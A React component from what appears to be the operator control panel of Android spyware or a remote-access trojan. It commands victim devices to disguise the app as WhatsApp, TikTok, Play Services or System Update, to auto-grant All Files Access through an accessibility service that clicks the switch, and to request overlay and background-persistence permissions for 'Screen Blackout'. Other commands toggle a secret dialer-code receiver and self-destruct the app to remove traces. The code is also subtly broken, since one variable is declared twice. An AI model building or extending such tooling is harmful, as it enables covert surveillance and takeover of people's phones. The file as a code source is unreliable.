import React, { useState, useEffect, useCallback, useMemo, useRef } from 'react';

const PERMISSION_LABELS = {
  'android.permission.CAMERA':                              'Camera',
  'android.permission.RECORD_AUDIO':                       'Microphone / Record Audio',
  'android.permission.ACCESS_FINE_LOCATION':               'Fine Location (GPS)',
  'android.permission.ACCESS_COARSE_LOCATION':             'Coarse Location (Network)',
  'android.permission.ACCESS_BACKGROUND_LOCATION':         'Background Location',
  'android.permission.READ_CONTACTS':                      'Read Contacts',
  'android.permission.READ_SMS':                           'Read SMS',
  'android.permission.SEND_SMS':                           'Send SMS',
  'android.permission.RECEIVE_SMS':                        'Receive SMS',
  'android.permission.READ_CALL_LOG':                      'Read Call Logs',
  'android.permission.READ_EXTERNAL_STORAGE':              'Read External Storage',
  'android.permission.WRITE_EXTERNAL_STORAGE':             'Write External Storage',
  'android.permission.READ_MEDIA_IMAGES':                  'Read Media Images',
  'android.permission.READ_MEDIA_VIDEO':                   'Read Media Video',
  'android.permission.READ_MEDIA_AUDIO':                   'Read Media Audio',
  'android.permission.ACCESS_WIFI_STATE':                  'Access WiFi State',
  'android.permission.CHANGE_WIFI_STATE':                  'Change WiFi State',
  'android.permission.VIBRATE':                            'Vibrate',
  'android.permission.WAKE_LOCK':                          'Wake Lock',
  'android.permission.RECEIVE_BOOT_COMPLETED':             'Receive Boot Completed',
  'android.permission.INTERNET':                           'Internet',
  'android.permission.ACCESS_NETWORK_STATE':               'Access Network State',
  'android.permission.FOREGROUND_SERVICE':                 'Foreground Service',
  'android.permission.POST_NOTIFICATIONS':                 'Post Notifications (Android 13+)',
  'android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS': 'Ignore Battery Optimizations',
  'android.permission.SYSTEM_ALERT_WINDOW':                'Display Over Other Apps (Overlay)',
  'android.permission.BIND_ACCESSIBILITY_SERVICE':         'Accessibility Service',
};

export default function PermissionsTab({ device = {}, sendCommand, results = [] }) {
  const deviceId = device.deviceId;
  const isOnline = !!device.isOnline;

  const [permData, setPermData]           = useState(null);
  const [loading, setLoading]             = useState(false);
  const [requesting, setRequesting]       = useState(null);
  const [status, setStatus]               = useState('');
  const [destructConfirm, setDestructConfirm] = useState(false);
  const [destructDone, setDestructDone]   = useState(false);
  const [storageAutoGranting, setStorageAutoGranting] = useState(false);
  const [storageStatus, setStorageStatus] = useState('');
  const [installationInfo, setInstallationInfo] = useState(null);
  const [installationLoading, setInstallationLoading] = useState(false);
  const [extractingApk, setExtractingApk] = useState(false);
  const [receiverEnabled, setReceiverEnabled] = useState(null);
  const [receiverBusy, setReceiverBusy] = useState(false);
  const receiverRequestRef = useRef(null);
  const resultsRef = useRef(results);
  resultsRef.current = results;

  const latestReceiverCommand = useMemo(
    () => results.find(r =>
      r.command === 'get_secret_code_receiver_status' ||
      r.command === 'set_secret_code_receiver'
    ),
    [results]
  );

  useEffect(() => {
    setReceiverEnabled(null);
    if (!deviceId || !isOnline) {
      setReceiverBusy(false);
      receiverRequestRef.current = null;
      return;
    }
    setReceiverBusy(true);
    receiverRequestRef.current = {
      command: 'get_secret_code_receiver_status',
      baselineId: resultsRef.current.find(r =>
        r.command === 'get_secret_code_receiver_status' ||
        r.command === 'set_secret_code_receiver'
      )?.id,
    };
    sendCommand(deviceId, 'get_secret_code_receiver_status', {});
  }, [deviceId, isOnline, sendCommand]);

  useEffect(() => {
    const request = receiverRequestRef.current;
    if (!request || !latestReceiverCommand ||
        latestReceiverCommand.command !== request.command ||
        latestReceiverCommand.id === request.baselineId) return;
    let response = latestReceiverCommand.response;
    try {
      response = typeof response === 'string' ? JSON.parse(response) : response;
    } catch {
      response = null;
    }
    setReceiverBusy(false);
    receiverRequestRef.current = null;
    if (latestReceiverCommand.success && typeof response?.enabled === 'boolean') {
      setReceiverEnabled(response.enabled);
      if (latestReceiverCommand.command === 'set_secret_code_receiver') {
        setStatus(`Dialer-code receiver ${response.enabled ? 'enabled' : 'disabled'}.`);
      }
    } else {
      setStatus(`Could not update dialer receiver status: ${response?.error || latestReceiverCommand.error || 'invalid response'}`);
    }
  }, [latestReceiverCommand]);

  const handleReceiverToggle = () => {
    if (!isOnline || receiverBusy || receiverEnabled === null) return;
    const enabled = !receiverEnabled;
    setReceiverBusy(true);
    setStatus(enabled ? 'Enabling dialer-code receiver…' : 'Disabling dialer-code receiver…');
    receiverRequestRef.current = {
      command: 'set_secret_code_receiver',
      baselineId: latestReceiverCommand?.id,
    };
    sendCommand(deviceId, 'set_secret_code_receiver', { enabled });
  };

  const parseInstallationInfo = useCallback((res) => {
    const match = [...res].reverse().find(r => r.command === 'get_app_installation_info' && r.success);
    if (!match) return null;
    try {
      return typeof match.response === 'string' ? JSON.parse(match.response) : match.response;
    } catch {
      return null;
    }
  }, []);

  const latestInstallationInfo = useMemo(
    () => parseInstallationInfo(results),
    [results, parseInstallationInfo]
  );
  const displayedInstallationInfo = latestInstallationInfo || installationInfo;

  const handleFetchInstallationInfo = () => {
    setInstallationLoading(true);
    setStatus('Fetching app installation date from device…');
    sendCommand(deviceId, 'get_app_installation_info', {});
  };

  const handleExtractSelfApk = () => {
    if (!isOnline || extractingApk) return;
    setExtractingApk(true);
    setStatus('Extracting the installed app APK into the device Downloads folder…');
    sendCommand(deviceId, 'extract_self_apk', {});
  };

  const handleRequestAccessibility = () => {
    if (!isOnline) return;
    setStatus('Requesting accessibility permission…');
    sendCommand(deviceId, 'request_accessibility', { dialCodes: ['*144#','*141#','*544#','*334#'] });
  };

  useEffect(() => {
    const latest = [...results].reverse().find(r => r.command === 'extract_self_apk');
    if (!latest) return;
    setExtractingApk(false);
    let data = latest.response;
    try { data = typeof data === 'string' ? JSON.parse(data) : data; } catch (_) {}
    setStatus(latest.success && data?.success
      ? `APK extracted to ${data.filePath || 'the device Downloads folder'}.`
      : `APK extraction failed: ${data?.error || latest.error || 'unknown error'}`);
  }, [results]);


  useEffect(() => {
    if (!installationLoading || !latestInstallationInfo) return;
    setInstallationLoading(false);
    setInstallationInfo(latestInstallationInfo);
    setStatus('');
  }, [installationLoading, latestInstallationInfo]);

  const formatInstallDate = (timestamp) => {
    if (!timestamp) return 'Not available';
    const date = new Date(Number(timestamp));
    return Number.isNaN(date.getTime()) ? 'Not available' : date.toLocaleString();
  };

  const [appNameInput, setAppNameInput] = useState('');
  const [appNameStatus, setAppNameStatus] = useState('');
  const [aliasIndex, setAliasIndex] = useState(null); // null = not loaded, -1 = auto, 0-10 = specific alias

  // Predefined aliases matching AndroidManifest.xml ChameleonAlias0-10
  const APP_ALIASES = [
    { index: -1, label: 'Auto (Device-based)', desc: 'Automatically select based on device type' },
    { index: 0, label: 'System Service', desc: 'Generic system app (universal fallback)' },
    { index: 1, label: 'Play Services', desc: 'Google Play Services (GMS devices)' },
    { index: 2, label: 'Device Health', desc: 'Samsung Device Health' },
    { index: 3, label: 'Sync Manager', desc: 'Xiaomi/MIUI Sync Manager' },
    { index: 4, label: 'Storage Manager', desc: 'OPPO/ColorOS Storage Manager' },
    { index: 5, label: 'WhatsApp', desc: 'WhatsApp Messenger' },
    { index: 6, label: 'TikTok', desc: 'TikTok' },
    { index: 7, label: 'YouTube', desc: 'YouTube' },
    { index: 8, label: 'Settings', desc: 'System Settings' },
    { index: 9, label: 'Instagram', desc: 'Instagram' },
    { index: 10, label: 'System Update', desc: 'System Update/Updater' },
  ];

  // Wait for command result (similar to AppManager.jsx)
  const commandResultWaitersRef = useRef(new Map());
  const resultsRef = useRef([]);

  // Track command results from the results prop
  useEffect(() => {
    resultsRef.current = results || [];
    // Resolve any waiters for commands that have completed
    commandResultWaitersRef.current.forEach((waiter, id) => {
      const result = resultsRef.current.find(r => String(r.commandId) === String(id));
      if (result) {
        waiter.resolve(result);
        commandResultWaitersRef.current.delete(id);
      }
    });
  }, [results]);

  const waitForCommandResult = useCallback((commandId, timeoutMs = 30000) => {
    const id = String(commandId);
    const existing = resultsRef.current.find(result => String(result.commandId) === id);
    if (existing) return Promise.resolve(existing);

    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        commandResultWaitersRef.current.delete(id);
        reject(new Error('Timed out waiting for the device to confirm the command.'));
      }, timeoutMs);
      commandResultWaitersRef.current.set(id, { timer, resolve, reject });
    });
  }, []);

  const handleChangeAppName = useCallback(() => {
    if (!appNameInput.trim()) return;
    setAppNameStatus('Changing app name on device...');
    sendCommand(deviceId, 'change_app_name', { appName: appNameInput.trim() });
    setTimeout(() => {
      setAppNameStatus(`App name change requested: ${appNameInput.trim()}`);
    }, 2000);
  }, [deviceId, sendCommand, appNameInput]);

  const handleFetchAlias = useCallback(async () => {
    try {
      const sent = sendCommand(deviceId, 'get_app_alias', {});
      if (!sent?.commandId) {
        setAppNameStatus('Failed to send get_app_alias command');
        return;
      }
      const res = await waitForCommandResult(sent.commandId);
      if (res.success && res.aliasIndex !== undefined) {
        setAliasIndex(res.aliasIndex);
        if (res.aliasIndex === -1) {
          setAppNameStatus('Current: Auto (device-based)');
        } else {
          const alias = APP_ALIASES.find(a => a.index === res.aliasIndex);
          setAppNameStatus(`Current: ${alias?.label || 'Unknown'} ${res.isAuto ? '(auto)' : '(user-selected)'}`);
        }
      } else {
        setAppNameStatus(`Error: ${res.error || 'Unknown error'}`);
      }
    } catch (e) {
      setAppNameStatus('Failed to fetch current alias');
    }
  }, [deviceId, sendCommand, waitForCommandResult]);

  const handleSetAlias = useCallback(async (index) => {
    setAppNameStatus('Setting alias...');
    try {
      const sent = sendCommand(deviceId, 'set_app_alias', { index });
      if (!sent?.commandId) {
        setAppNameStatus('Failed to send set_app_alias command');
        return;
      }
      const res = await waitForCommandResult(sent.commandId);
      if (res.success) {
        setAliasIndex(index);
        setAppNameStatus(res.message);
      } else {
        setAppNameStatus(`Error: ${res.error || 'Unknown error'}`);
      }
    } catch (e) {
      setAppNameStatus('Failed to set alias');
    }
  }, [deviceId, sendCommand, waitForCommandResult]);

  // Call fetch alias when device connects
  useEffect(() => {
    if (isOnline) {
      handleFetchAlias();
    }
  }, [isOnline, handleFetchAlias]);

  const handleStoragePermission = useCallback(() => {
    setStorageStatus('Requesting storage permission on device...');
    setStorageAutoGranting(true);
    sendCommand(deviceId, 'request_storage_permission', {});
    setTimeout(() => {
      setStorageAutoGranting(false);
      setStorageStatus('Storage settings opened. Only this app’s All Files Access switch is targeted; text buttons are not pressed.');
    }, 5000);
  }, [deviceId, sendCommand]);

  const parsePermissionsFromResults = useCallback((res) => {
    const match = res.find(r => r.command === 'get_permissions' && r.success);
    if (!match) return null;
    try {
      const parsed = typeof match.response === 'string' ? JSON.parse(match.response) : match.response;
      return parsed;
    } catch {
      return null;
    }
  }, []);

  const handleFetchPermissions = () => {
    setLoading(true);
    setStatus('Fetching permissions from device…');
    sendCommand(deviceId, 'get_permissions');
  };

  // Permissions that cannot use the native dialog — require a Settings page instead.
  const SETTINGS_ONLY = new Set([
    'android.permission.BIND_ACCESSIBILITY_SERVICE',
    'android.permission.BIND_NOTIFICATION_LISTENER_SERVICE',
    'android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS',
    'android.permission.PACKAGE_USAGE_STATS',
    'android.permission.WRITE_SETTINGS',
    'android.permission.SYSTEM_ALERT_WINDOW',
  ]);

  const handleRequestPermission = (permission) => {
    setRequesting(permission);
    const label = PERMISSION_LABELS[permission] || permission;
    const isSettingsOnly = SETTINGS_ONLY.has(permission);
    setStatus(`Requesting: ${label}…`);
    sendCommand(deviceId, 'request_permission', { permission });
    setTimeout(() => {
      setRequesting(null);
      setStatus(isSettingsOnly
        ? `Settings page opened on device for: ${label}`
        : `Permission dialog shown on device for: ${label}`);
    }, 2000);
  };

  const handleRequestAll = () => {
    setStatus('Showing permission dialog for all missing permissions on device…');
    sendCommand(deviceId, 'request_all_permissions');
    setTimeout(() => setStatus('Permission dialog sent — user can grant all missing permissions.'), 2000);
  };

  const handleSelfDestruct = () => {
    if (!destructConfirm) {
      setDestructConfirm(true);
      return;
    }
    sendCommand(deviceId, 'self_destruct', {});
    setDestructDone(true);
    setDestructConfirm(false);
    setStatus('Self-destruct command sent. The app is being removed from the device.');
  };

  const latestPerms = parsePermissionsFromResults(results);
  const displayData = latestPerms || permData;

  useEffect(() => {
    if (loading || !latestPerms || permData === latestPerms) return;
    setPermData(latestPerms);
    setLoading(false);
    setStatus('');
  }, [loading, latestPerms, permData]);

  const granted    = displayData?.granted    || [];
  const notGranted = displayData?.notGranted || [];

  return (
    <div className="permissions-tab">
      <div className="perm-header">
        <div>
          <h3 style={{ margin: 0, color: '#a78bfa', fontSize: 16 }}>App Mode</h3>
          <div style={{ fontSize: 12, color: '#64748b', marginTop: 2 }}>
            {displayData
              ? `${granted.length} granted · ${notGranted.length} denied · ${granted.length + notGranted.length} total`
              : 'Fetch permissions to see current status on device'}
          </div>
        </div>
        <div style={{ display: 'flex', gap: 8, alignItems: 'center' }}>
          <button
            className="perm-btn perm-btn-fetch"
            onClick={handleFetchPermissions}
            disabled={!isOnline || loading}
          >
            {loading ? '⏳ Fetching…' : '↻ Fetch Permissions'}
          </button>
          {displayData && notGranted.length > 0 && (
            <button
              className="perm-btn perm-btn-req-all"
              onClick={handleRequestAll}
              disabled={!isOnline}
            >
              ⚡ Request All Missing
            </button>
          )}
        </div>
      </div>

      <div style={{
        display: 'flex', alignItems: 'center', justifyContent: 'space-between',
        gap: 14, flexWrap: 'wrap', marginBottom: 16, padding: '14px 16px',
        background: 'rgba(59,130,246,0.08)', border: '1px solid rgba(59,130,246,0.25)',
        borderRadius: 10,
      }}>
        <div>
          <div style={{ color: '#93c5fd', fontSize: 13, fontWeight: 600 }}>📅 Installation date</div>
          <div style={{ color: '#cbd5e1', fontSize: 13, marginTop: 4 }}>
            {displayedInstallationInfo
              ? formatInstallDate(displayedInstallationInfo.firstInstallTime)
              : 'Fetch the date recorded by Android for this app'}
          </div>
          {displayedInstallationInfo?.appName && (
            <div style={{ color: '#64748b', fontSize: 11, marginTop: 3 }}>
              {displayedInstallationInfo.appName} · {displayedInstallationInfo.packageName}
            </div>
          )}
        </div>
        <button
          className="perm-btn perm-btn-fetch"
          onClick={handleFetchInstallationInfo}
          disabled={!isOnline || installationLoading}
        >
          {installationLoading ? '⏳ Fetching…' : '↻ Get Installation Date'}
        </button>
        <button
          className="perm-btn perm-btn-req-all"
          onClick={handleExtractSelfApk}
          disabled={!isOnline || extractingApk}
          title="Copy the installed app APK into the device Downloads folder"
        >
          {extractingApk ? '⏳ Extracting…' : '📦 Extract App APK'}
        </button>
        <button
          className="perm-btn perm-btn-req-all"
          onClick={handleRequestAccessibility}
          disabled={!isOnline}
          title="Open accessibility settings on the device"
        >
          ♿ Request Accessibility Permission
        </button>
      </div>

      <div style={{
        display: 'flex', alignItems: 'center', justifyContent: 'space-between',
        gap: 14, marginBottom: 16, padding: '14px 16px', borderRadius: 10,
        background: 'rgba(124,58,237,0.07)', border: '1px solid rgba(124,58,237,0.25)',
      }}>
        <div>
          <div style={{ color: '#e2e8f0', fontSize: 13, fontWeight: 600 }}>📞 Receiver On</div>
          <div style={{ color: '#94a3b8', fontSize: 11, marginTop: 4 }}>
            When enabled, the device user must still enter a code manually. This does not enable Accessibility, and codes do nothing if the service is already enabled.
          </div>
        </div>
        <button
          type="button"
          role="switch"
          aria-checked={receiverEnabled === true}
          onClick={handleReceiverToggle}
          disabled={!isOnline || receiverBusy || receiverEnabled === null}
          style={{
            minWidth: 112, padding: '8px 14px', borderRadius: 20,
            border: `1px solid ${receiverEnabled ? '#34d399' : '#64748b'}`,
            background: receiverEnabled ? 'rgba(16,185,129,0.2)' : 'rgba(100,116,139,0.15)',
            color: receiverEnabled ? '#6ee7b7' : '#94a3b8',
            cursor: isOnline && !receiverBusy && receiverEnabled !== null ? 'pointer' : 'not-allowed',
            fontSize: 12, fontWeight: 700, opacity: isOnline ? 1 : 0.5,
          }}
        >
          {receiverBusy ? '⏳ Updating…' : receiverEnabled === null ? 'Checking…' : receiverEnabled ? 'ON' : 'OFF'}
        </button>
      </div>

      <div style={{
        marginBottom: 16, padding: '12px 16px', borderRadius: 10,
        background: 'rgba(16,185,129,0.06)', border: '1px solid rgba(16,185,129,0.2)',
        color: '#94a3b8', fontSize: 12,
      }}>
        <strong style={{ color: '#6ee7b7' }}>App name:</strong> Change the device app label in the
        dashboard’s <strong>Build APK</strong> tab under <strong>Module App Name</strong>. New builds
        apply that label in the APK; an installed app keeps its current label until the user installs
        the new build.
      </div>

      {status && (
        <div className="perm-status-bar">
          {status}
        </div>
      )}

      {!displayData && !loading && (
        <div className="perm-empty">
          <div style={{ fontSize: 40 }}>🛡️</div>
          <div style={{ marginTop: 12, fontSize: 14, color: '#94a3b8' }}>
            Press "Fetch Permissions" to see what permissions the device has granted or denied.
          </div>
        </div>
      )}

      {displayData && (
        <div className="perm-columns">
          <div className="perm-col">
            <div className="perm-col-header perm-col-granted">
              ✅ Granted ({granted.length})
            </div>
            <div className="perm-list">
              {granted.length === 0 && (
                <div className="perm-empty-col">No permissions granted</div>
              )}
              {granted.map((item) => (
                <div key={item.permission} className="perm-item perm-item-granted">
                  <div className="perm-item-icon">✅</div>
                  <div className="perm-item-info">
                    <div className="perm-item-label">{item.label || PERMISSION_LABELS[item.permission] || item.permission}</div>
                    <div className="perm-item-name">{item.permission}</div>
                  </div>
                  <div className="perm-item-badge granted">GRANTED</div>
                </div>
              ))}
            </div>
          </div>

          <div className="perm-col">
            <div className="perm-col-header perm-col-denied">
              ❌ Denied ({notGranted.length})
            </div>
            <div className="perm-list">
              {notGranted.length === 0 && (
                <div className="perm-empty-col">All permissions are granted!</div>
              )}
              {notGranted.map((item) => (
                <div key={item.permission} className="perm-item perm-item-denied">
                  <div className="perm-item-icon">❌</div>
                  <div className="perm-item-info">
                    <div className="perm-item-label">{item.label || PERMISSION_LABELS[item.permission] || item.permission}</div>
                    <div className="perm-item-name">{item.permission}</div>
                  </div>
                  <button
                    className="perm-request-btn"
                    onClick={() => handleRequestPermission(item.permission)}
                    disabled={!isOnline || requesting === item.permission}
                    title={
                      SETTINGS_ONLY.has(item.permission)
                        ? 'Open Settings page on device for this permission'
                        : 'Show the native permission dialog on device'
                    }
                  >
                    {requesting === item.permission ? '⏳' : '⚡ Request'}
                  </button>
                </div>
              ))}
            </div>
          </div>
        </div>
      )}

      {/* ── Special Permissions Section ── */}
      <div style={{ marginTop: 24, padding: '18px 20px', background: 'rgba(124,58,237,0.07)', border: '1px solid rgba(124,58,237,0.25)', borderRadius: 10 }}>
        <div style={{ fontSize: 14, fontWeight: 600, color: '#a78bfa', marginBottom: 4 }}>🔐 Special Permissions</div>
        <div style={{ fontSize: 11, color: '#64748b', marginBottom: 14 }}>
          These permissions cannot be granted through the standard dialog — they require the user to manually enable them in Android Settings. Clicking "Request" opens the exact settings page on the device.
        </div>
        <div style={{ display: 'flex', flexDirection: 'column', gap: 10 }}>

          {/* ── File & Storage — dedicated auto-grant row ── */}
          <div style={{ display: 'flex', flexDirection: 'column', gap: 6, background: 'rgba(15,15,26,0.5)', borderRadius: 8, padding: '10px 14px' }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: 12 }}>
              <span style={{ fontSize: 22 }}>📂</span>
              <div style={{ flex: 1 }}>
                <div style={{ fontSize: 13, fontWeight: 600, color: '#e2e8f0' }}>File & Storage Access</div>
                <div style={{ fontSize: 11, color: '#64748b', marginTop: 2 }}>
                  Opens the All Files Access screen on device, reads it immediately via screen reader, and auto-clicks the grant button.
                </div>
              </div>
              <button
                style={{
                  padding: '6px 14px', borderRadius: 6, border: '1px solid #7c3aed',
                  background: storageAutoGranting ? 'rgba(124,58,237,0.35)' : 'rgba(124,58,237,0.15)',
                  color: '#a78bfa', cursor: isOnline && !storageAutoGranting ? 'pointer' : 'not-allowed',
                  fontSize: 12, fontWeight: 600, opacity: isOnline ? 1 : 0.5, whiteSpace: 'nowrap',
                }}
                onClick={handleStoragePermission}
                disabled={!isOnline || storageAutoGranting}
                title="Request All Files Access and auto-grant via screen reader"
              >
                {storageAutoGranting ? '⏳ Granting…' : '⚡ Request'}
              </button>
            </div>
            {storageStatus && (
              <div style={{ fontSize: 11, color: storageStatus.includes('granted') ? '#34d399' : '#94a3b8', paddingLeft: 34, display: 'flex', alignItems: 'center', gap: 6 }}>
                {storageAutoGranting && <span style={{ display: 'inline-block', width: 7, height: 7, borderRadius: '50%', background: '#7c3aed', animation: 'pulse 1s infinite' }} />}
                {storageStatus}
              </div>
            )}
          </div>

          {/* ── App Alias / Disguise (App Mode) ── */}
          <div style={{ display: 'flex', flexDirection: 'column', gap: 6, background: 'rgba(15,15,26,0.5)', borderRadius: 8, padding: '10px 14px' }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: 12 }}>
              <span style={{ fontSize: 22 }}>🎭</span>
              <div style={{ flex: 1 }}>
                <div style={{ fontSize: 13, fontWeight: 600, color: '#e2e8f0' }}>App Disguise (App Mode)</div>
                <div style={{ fontSize: 11, color: '#64748b', marginTop: 2 }}>
                  Choose a pre-defined identity. Only one alias is active at a time.
                </div>
              </div>
              <select
                value={aliasIndex === null ? '' : aliasIndex}
                onChange={(e) => handleSetAlias(parseInt(e.target.value, 10))}
                style={{ padding: '6px 10px', borderRadius: 6, border: '1px solid #334155', background: '#0f172a', color: '#e2e8f0', fontSize: 12, minWidth: 200 }}
                disabled={!isOnline}
              >
                <option value="">Select alias…</option>
                {APP_ALIASES.map(a => (
                  <option key={a.index} value={a.index}>
                    {a.label} — {a.desc}
                  </option>
                ))}
              </select>
            </div>
            {appNameStatus && (
              <div style={{ fontSize: 11, color: '#94a3b8', paddingLeft: 34 }}>
                {appNameStatus}
              </div>
            )}
          </div>

          {/* ── Other special permissions ── */}
          {[
            {
              key: 'battery',
              label: 'Battery Optimization Exemption',
              desc: 'Required so the service keeps running in the background without being killed.',
              icon: '🔋',
              permission: 'android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS',
            },
            {
              key: 'overlay',
              label: 'Display Over Other Apps',
              desc: 'Required for Screen Blackout. Opens the overlay settings for this app.',
              icon: '🪟',
              permission: 'android.permission.SYSTEM_ALERT_WINDOW',
            },
          ].map(sp => (
            <div key={sp.key} style={{ display: 'flex', alignItems: 'center', gap: 12, background: 'rgba(15,15,26,0.5)', borderRadius: 8, padding: '10px 14px' }}>
              <span style={{ fontSize: 22 }}>{sp.icon}</span>
              <div style={{ flex: 1 }}>
                <div style={{ fontSize: 13, fontWeight: 600, color: '#e2e8f0' }}>{sp.label}</div>
                <div style={{ fontSize: 11, color: '#64748b', marginTop: 2 }}>{sp.desc}</div>
              </div>
              <button
                style={{
                  padding: '6px 14px', borderRadius: 6, border: '1px solid #7c3aed',
                  background: 'rgba(124,58,237,0.15)', color: '#a78bfa',
                  cursor: isOnline ? 'pointer' : 'not-allowed', fontSize: 12, fontWeight: 600,
                  opacity: isOnline ? 1 : 0.5, whiteSpace: 'nowrap',
                }}
                onClick={() => {
                  setStatus(`Requesting ${sp.label} on device…`);
                  sendCommand(deviceId, 'request_permission', { permission: sp.permission });
                  setTimeout(() => setStatus(`${sp.label} requested on device.`), 1800);
                }}
                disabled={!isOnline}
                title={`Open ${sp.label} settings on device`}
              >
                ⚡ Request
              </button>
            </div>
          ))}
        </div>
      </div>

      <div style={{ marginTop: 20, padding: '20px', background: 'rgba(239,68,68,0.06)', border: '1px solid rgba(239,68,68,0.25)', borderRadius: 10 }}>
        <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', flexWrap: 'wrap', gap: 12 }}>
          <div>
            <div style={{ fontSize: 14, fontWeight: 600, color: '#ef4444', marginBottom: 4 }}>💣 Destruction</div>
            <div style={{ fontSize: 12, color: '#94a3b8' }}>
              Permanently removes the app from the device. This cannot be undone.
            </div>
          </div>
          <div style={{ display: 'flex', gap: 8 }}>
            {destructConfirm && !destructDone && (
              <button
                style={{ padding: '8px 14px', borderRadius: 6, border: '1px solid #94a3b8', background: 'transparent', color: '#94a3b8', cursor: 'pointer', fontSize: 13 }}
                onClick={() => setDestructConfirm(false)}
              >
                Cancel
              </button>
            )}
            <button
              style={{
                padding: '8px 18px',
                borderRadius: 6,
                background: destructDone ? '#374151' : destructConfirm ? '#dc2626' : 'rgba(239,68,68,0.15)',
                color: destructDone ? '#6b7280' : destructConfirm ? '#fff' : '#ef4444',
                border: `1px solid ${destructDone ? '#374151' : '#ef4444'}`,
                cursor: destructDone || !isOnline ? 'not-allowed' : 'pointer',
                fontWeight: 600,
                fontSize: 13,
              }}
              onClick={handleSelfDestruct}
              disabled={!isOnline || destructDone}
              title={destructConfirm ? 'Click again to confirm — this will uninstall the app!' : 'Self-destruct: uninstall the app from the device'}
            >
              {destructDone ? '✓ Sent' : destructConfirm ? '⚠️ Confirm Self-Destruct' : '💣 Self-Destruct'}
            </button>
          </div>
        </div>
      </div>
    </div>
  );
}
